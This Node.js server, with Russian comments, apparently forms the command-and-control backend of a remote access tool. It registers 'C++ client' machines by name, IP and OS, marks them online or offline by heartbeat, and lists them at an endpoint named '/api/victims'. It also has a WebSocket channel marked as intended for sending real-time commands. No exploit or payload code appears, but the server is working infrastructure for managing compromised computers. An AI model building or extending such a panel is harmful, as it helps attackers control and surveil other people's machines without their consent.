const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

app.use(express.static(__dirname));
app.use(express.json());

// Хранилище клиентов (в памяти)
let clients = [];

// --- HTTP API: регистрация/пинг от C++ клиента ---
app.post('/api/register', (req, res) => {
    const { uid, pcName, ip, os } = req.body || {};
    if (!uid) return res.status(400).json({ error: 'uid required' });

    const existing = clients.find(c => c.uid === uid);
    if (existing) {
        existing.pcName = pcName || existing.pcName;
        existing.ip = ip || existing.ip;
        existing.os = os || existing.os;
        existing.lastSeen = Date.now();
        existing.status = 'online';
    } else {
        clients.push({
            uid,
            pcName: pcName || 'Unknown',
            ip: ip || '0.0.0.0',
            os: os || 'N/A',
            status: 'online',
            lastSeen: Date.now()
        });
    }
    res.json({ ok: true });
});

// --- HTTP API: список клиентов для сайта ---
app.get('/api/victims', (req, res) => {
    res.json(clients.map(c => ({
        uid: c.uid,
        pcName: c.pcName,
        ip: c.ip,
        os: c.os,
        status: c.status || 'online'
    })));
});

// Каждые 10 сек: кто не пинговал > 60 сек — оффлайн
setInterval(() => {
    const now = Date.now();
    clients.forEach(c => {
        if (now - (c.lastSeen || 0) > 60000) c.status = 'offline';
    });
}, 10000);

// --- WebSocket (на будущее, для команд в реальном времени) ---
wss.on('connection', (ws) => {
    console.log('WebSocket клиент подключен');

    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            if (data.type === 'register') {
                const existing = clients.find(c => c.uid === data.uid);
                if (existing) {
                    existing.socket = ws;
                    existing.status = 'online';
                    existing.lastSeen = Date.now();
                } else {
                    clients.push({
                        uid: data.uid,
                        pcName: data.pcName || 'Unknown',
                        ip: data.ip || '0.0.0.0',
                        os: data.os || 'N/A',
                        status: 'online',
                        lastSeen: Date.now(),
                        socket: ws
                    });
                }
            }
        } catch (e) {
            console.error('WS parse error:', e);
        }
    });

    ws.on('close', () => {
        clients = clients.filter(c => c.socket !== ws);
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Сервер запущен на порту ${PORT}`);
});
